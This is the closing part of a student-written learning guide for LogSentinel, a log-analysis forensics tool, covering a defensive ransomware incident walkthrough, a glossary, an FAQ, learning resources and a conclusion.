**09:45 - Collection**
- Malware scans for valuable files
- Identifies 50,000 patient records
- Prepares for encryption

**Logs show**:
```
File Access: sarah.jones - 50,000 files accessed in 10 minutes
```

**LogSentinel detects**: Rule 12 (Bulk File Access) fires

**10:00 - Encryption**
- Ransomware encrypts all files
- Adds .locked extension
- Deletes backup files

**Logs show**:
```
File Modification: 50,000 files renamed to .locked
File Deletion: Backup files deleted
```

**10:15 - Ransom Demand**
- Ransom note displayed on all screens
- Demands $500,000 in Bitcoin
- Threatens to publish patient data

**10:20 - Discovery**
- IT helpdesk flooded with calls
- "All my files are encrypted!"
- Security team investigates

**LogSentinel Analysis**:
```
Ransomware Attack Detected:
Entry Point: sarah.jones computer
Attack Vector: Phishing email
Malware: Ransomware (DGA-based C2)
Spread: 3 systems (workstation, fileserver, database)
Impact: 50,000 patient records encrypted
Timeline: 08:00 - 10:15 (2 hours 15 minutes)

Attack Chain:
Initial Access (Phishing) → Execution (Malware) → Persistence (Scheduled Task) 
→ Lateral Movement → Collection → Impact (Encryption)

Severity: CRITICAL
```

**Immediate Response**:
1. **Isolate infected systems** from network
2. **Preserve evidence** (disk images, memory dumps)
3. **Notify authorities** (FBI, HHS for healthcare breach)
4. **Activate incident response team**
5. **Do NOT pay ransom** (no guarantee of decryption)

**Recovery**:
1. **Restore from backups** (luckily, offsite backups existed)
2. **Rebuild infected systems** from scratch
3. **Reset all passwords**
4. **Patch vulnerabilities**
5. **Implement email filtering**

**Outcome**:
- Systems restored in 48 hours
- No ransom paid
- No patient data leaked
- Cost: $200,000 (downtime, recovery, consulting)

**How LogSentinel Helped**:
- Detected DGA domain (early warning)
- Identified patient zero (Sarah's computer)
- Mapped attack progression
- Provided timeline for authorities
- Identified all affected systems

**Prevention for Future**:
1. **Email security**: Block phishing emails
2. **User training**: Teach employees to recognize phishing
3. **Endpoint protection**: Antivirus, EDR
4. **Network segmentation**: Limit lateral movement
5. **Backup strategy**: Offsite, immutable backups
6. **Incident response plan**: Practice ransomware scenarios

---

### Key Takeaways from These Scenarios

**Common Patterns**:
1. Attacks follow predictable stages (kill chain)
2. Early detection is critical
3. Logs tell the complete story
4. Correlation reveals the full picture

**How LogSentinel Helps**:
1. **Automated detection**: No manual log review needed
2. **Real-time alerts**: Catch attacks as they happen
3. **Complete timeline**: Understand what happened
4. **Evidence preservation**: SHA-256 hashes for court
5. **Actionable recommendations**: Know what to do next

**Remember**:
- **Prevention is better than cure**: Use LogSentinel proactively
- **Monitor continuously**: Don't wait for breach to analyze logs
- **Act quickly**: Minutes matter in incident response
- **Learn from incidents**: Update defenses based on findings



---

## 10. Glossary of Terms

### A-C

**Alert**: A notification that suspicious activity was detected

**Apache**: Popular web server software (like nginx)

**API (Application Programming Interface)**: Way for programs to talk to each other

**Attack Chain**: Sequence of steps an attacker takes

**Authentication**: Proving who you are (username + password)

**Brute Force**: Guessing passwords by trying many combinations

**C2 (Command and Control)**: Server that controls malware

**Chart.js**: JavaScript library for creating charts

**Cloud**: Servers on the internet (AWS, Azure, GCP)

**Correlation**: Connecting related events together

**CRITICAL**: Highest severity level (immediate action required)

### D-F

**Dashboard**: Visual display of data with charts

**Database**: Organized collection of data (like SQLite)

**Detection Rule**: Logic that identifies suspicious activity

**DGA (Domain Generation Algorithm)**: Malware technique to generate random domain names

**DNS (Domain Name System)**: Converts domain names to IP addresses (like a phone book)

**Docker**: Technology for running applications in containers

**Entropy**: Measure of randomness (high entropy = random characters)

**Event**: Single log entry (one line in a log file)

**EVTX**: Windows Event Log binary format

**Exfiltration**: Stealing data out of the network

**Firewall**: Security system that blocks unwanted network traffic

**Flask**: Python web framework

### G-I

**Geolocation**: Finding physical location of an IP address

**HIGH**: Second-highest severity level

**HTML**: Language for creating web pages

**HTTP**: Protocol for web communication

**INFO**: Lowest severity level (informational only)

**Initial Access**: First entry into a system

**IOC (Indicator of Compromise)**: Evidence of attack (malicious IP, domain, hash)

**IP Address**: Unique identifier for a computer on network (like 192.168.1.5)

**iptables**: Linux firewall software

### J-L

**Jinja2**: Python templating engine for HTML

**JSON**: Data format (JavaScript Object Notation)

**Kill Chain**: Stages of a cyber attack

**Lateral Movement**: Spreading from one system to another

**Linux**: Open-source operating system

**Log**: Record of events (like a diary)

**LOW**: Second-lowest severity level

### M-O

**Malware**: Malicious software (viruses, ransomware, trojans)

**MEDIUM**: Middle severity level

**MITRE ATT&CK**: Framework for categorizing attack techniques

**Normalization**: Converting different formats to one standard format

**Nginx**: Popular web server software (like Apache)

### P-R

**Pandas**: Python library for data analysis

**Parser**: Code that reads and extracts information from logs

**PDF**: Portable Document Format (for reports)

**Persistence**: Maintaining access after reboot

**Port**: Number that identifies a service (like 22 for SSH, 80 for HTTP)

**Port Scan**: Testing many ports to find open services

**Privilege Escalation**: Getting administrator rights

**Ransomware**: Malware that encrypts files and demands payment

**Reconnaissance**: Gathering information about target

**Regex (Regular Expression)**: Pattern for matching text

**ReportLab**: Python library for creating PDFs

**Reverse Shell**: Backdoor that gives attacker command-line access

### S-U

**Session**: Group of related events from same attacker

**Severity**: How serious a threat is (CRITICAL, HIGH, MEDIUM, LOW, INFO)

**SHA-256**: Cryptographic hash function (creates unique fingerprint of file)

**SIEM (Security Information and Event Management)**: System for collecting and analyzing security logs

**SQL Injection**: Attack that exploits database vulnerabilities

**SQLite**: Lightweight database (no server required)

**SSH (Secure Shell)**: Protocol for remote login (port 22)

**Sudo**: Linux command to run as administrator

**Syslog**: Standard log format for Unix/Linux

**Timestamp**: Date and time when event occurred

**TLD (Top-Level Domain)**: Last part of domain name (.com, .org, .tk)

**UTC (Coordinated Universal Time)**: Standard time zone (no daylight saving)

### V-Z

**VPC (Virtual Private Cloud)**: Private network in cloud

**WAL (Write-Ahead Logging)**: SQLite mode for better performance

**Web Server**: Software that serves websites (Apache, Nginx)

**Windows Event Log**: Windows system log format

**XSS (Cross-Site Scripting)**: Web attack that injects malicious scripts

---

## 11. Frequently Asked Questions

### General Questions

**Q: Do I need to be a cybersecurity expert to use LogSentinel?**
A: No! The tool is designed for beginners. It automatically detects log formats, runs detection rules, and generates reports. Just upload logs and read the dashboard.

**Q: Is LogSentinel free?**
A: Yes! It's open-source and completely free to use.

**Q: What operating systems does it support?**
A: Windows, Linux, and macOS. Requires Python 3.11+.

**Q: Can I use it for my company?**
A: Yes! It's suitable for small to medium businesses. Large enterprises may need additional features.

**Q: Is it legal to analyze logs?**
A: Yes, if you own the systems or have permission. Don't analyze logs from systems you don't own.

### Technical Questions

**Q: How many logs can it handle?**
A: Tested with 10 million+ events. Performance depends on your hardware.

**Q: Does it work in real-time?**
A: Currently batch processing only. Real-time streaming is planned for future.

**Q: Can I add custom detection rules?**
A: Yes! Edit `core/rules.py` and add your own rule function.

**Q: What if my log format isn't supported?**
A: You can create a custom parser. See `parsers/` folder for examples.

**Q: Does it require internet connection?**
A: Only for IP geolocation (optional). Everything else works offline.

### Usage Questions

**Q: How long does processing take?**
A: Depends on file size. Typical: 1MB = 5 seconds, 100MB = 1-2 minutes, 500MB = 3-5 minutes.

**Q: Can I analyze multiple cases simultaneously?**
A: Yes! Each case is independent.

**Q: Can multiple analysts work on same case?**
A: Yes, but not simultaneously (SQLite limitation). Use PostgreSQL for multi-user.

**Q: How do I export data?**
A: Use the Query Engine to filter events, then export as CSV.

**Q: Can I delete a case?**
A: Not through UI currently. Manually delete from database if needed.

### Security Questions

**Q: Is my data secure?**
A: Data stored locally in SQLite database. No cloud upload. You control the data.

**Q: Does it send data to external servers?**
A: Only for IP geolocation (ip-api.com). You can disable this.

**Q: Can I use it for compliance (GDPR, HIPAA)?**
A: Yes! SHA-256 hashing ensures evidence integrity. Reports suitable for audits.

**Q: What about false positives?**
A: ~8% false positive rate. Review alerts before taking action.

**Q: Can attackers detect LogSentinel?**
A: No. It's passive analysis tool. Doesn't interact with monitored systems.

---

## 12. Next Steps

### For Beginners

1. **Install LogSentinel**: Follow installation guide in README.md
2. **Try sample logs**: Use files in `Testing_Logs_File/` folder
3. **Read this guide**: Understand concepts before diving in
4. **Practice**: Create test cases, upload logs, explore dashboard
5. **Learn MITRE ATT&CK**: Visit attack.mitre.org

### For Intermediate Users

1. **Customize detection rules**: Adjust thresholds in `core/rules.py`
2. **Create custom parsers**: Add support for your log formats
3. **Integrate with SIEM**: Use API endpoints for automation
4. **Contribute**: Submit bug reports, feature requests on GitHub
5. **Share knowledge**: Write blog posts, create tutorials

### For Advanced Users

1. **Extend functionality**: Add machine learning, real-time streaming
2. **Optimize performance**: Database tuning, caching strategies
3. **Build integrations**: Connect to ticketing systems, SOAR platforms
4. **Conduct research**: Publish papers on detection techniques
5. **Mentor others**: Help beginners learn digital forensics

### Learning Resources

**Free Courses**:
- Cybrary: Introduction to IT & Cybersecurity
- SANS Cyber Aces: Free tutorials
- TryHackMe: Hands-on cybersecurity training

**Books**:
- "The Art of Memory Forensics" by Michael Hale Ligh
- "Practical Malware Analysis" by Michael Sikorski
- "Blue Team Handbook" by Don Murdoch

**Websites**:
- MITRE ATT&CK: attack.mitre.org
- SANS Reading Room: sans.org/reading-room
- NIST Cybersecurity Framework: nist.gov/cyberframework

**Communities**:
- Reddit: r/cybersecurity, r/netsec
- Discord: Many cybersecurity servers
- Twitter: Follow #infosec, #dfir hashtags

---

## 13. Conclusion

**Congratulations!** You've completed the LogSentinel learning guide!

You now understand:
- ✅ What digital forensics is and why it matters
- ✅ How security logs work (7 different formats)
- ✅ The complete LogSentinel workflow (10 steps)
- ✅ MITRE ATT&CK framework and technique IDs
- ✅ All 13 dashboard charts and how to read them
- ✅ All 22 detection rules and what they catch
- ✅ How attack chains work and why they matter
- ✅ How to analyze a real attack from start to finish
- ✅ Real-world attack scenarios and lessons learned

**Remember**:
- **Practice makes perfect**: The more logs you analyze, the better you'll get
- **Stay curious**: Always ask "why?" when you see suspicious activity
- **Keep learning**: Cybersecurity evolves daily, stay updated
- **Share knowledge**: Help others learn, contribute to community
- **Think like an attacker**: Understanding attack techniques helps you defend

**You're now ready to**:
1. Analyze security logs professionally
2. Detect and respond to cyber attacks
3. Generate forensic reports for management
4. Contribute to your organization's security
5. Build a career in cybersecurity!

**Thank you for learning with LogSentinel!**

---

**Document Information**:
- **Version**: 1.0
- **Last Updated**: April 3, 2026
- **Authors**: Maaz Ansari 
- **Course**: CYC303 - Digital Forensics
- **Institution**: COMSATS University ISlamabad

**Need Help?**
- Review the README: `README.md`
- Contact the development team: https://maazansari.vercel.app

**Happy Analyzing! 🔍🛡️**
